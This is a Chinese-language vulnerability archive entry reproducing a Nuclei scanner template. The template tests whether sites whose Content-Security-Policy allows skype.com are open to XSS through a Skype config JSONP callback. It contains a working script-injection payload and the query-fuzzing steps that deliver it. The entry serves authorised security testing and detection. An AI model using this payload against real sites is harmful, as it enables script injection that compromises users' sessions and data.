---
title: 'skype-config-csp-bypass: Content-Security-Policy Bypass - Skype Config'
cve: ''
severity: 中危
type: ''
vendor: ''
product: skype-config-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/skype-config-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/QK8h2faxJN1aUuhmxLVhh7DKpdycO7RIroObSClyqQmYLow1oUshYQ0qtiUuyOHsarva9YcMslBS4lcz0MyIKtrjpfJCG8aSYkh9yy5RWlSqDYtm1LE
references:
- https://github.com/projectdiscovery/nuclei/issues/6013
- https://medium.com/@numanturle/microsoft-teams-cross-site-scripting-xss-bypass-csp-8b4a7f5fccbf
- https://jayateerthag.medium.com/multiple-xss-in-skype-com-81d65919ed24
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
---

# skype-config-csp-bypass: Content-Security-Policy Bypass - Skype Config

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QK8h2faxJN1aUuhmxLVhh7DKpdycO7RIroObSClyqQmYLow1oUshYQ0qtiUuyOHsarva9YcMslBS4lcz0MyIKtrjpfJCG8aSYkh9yy5RWlSqDYtm1LE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：skype-config-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: skype-config-csp-bypass

info:
  name: Content-Security-Policy Bypass - Skype Config
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,skype-config,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "skype.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: skype_config_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://a.config.skype.com/config/v1/SkypeLyncWebExperience/905_1.2.5.0?apikey=shareButton&fingerprint=0487c2fb-967c-4d8d-9635-75249326f72e&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "skype_config_csp_xss == true"
# digest: 4a0a00473045022100dc59de64ea7e73d710968e497d4a74927e05d3b6abd2e0c4f54d751847b65753022038cd76609b34f51e8b7b176e5e2a03a54d8ade400ceeffd6f7e7c33a8a3d744c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_skype-config-csp-bypass-content-security-policy-bypass-skype-config.yaml`](../../pocs/2025/2025_skype-config-csp-bypass-content-security-policy-bypass-skype-config.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/skype-config-csp-bypass.yaml
- https://github.com/projectdiscovery/nuclei/issues/6013
- https://medium.com/@numanturle/microsoft-teams-cross-site-scripting-xss-bypass-csp-8b4a7f5fccbf
- https://jayateerthag.medium.com/multiple-xss-in-skype-com-81d65919ed24
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
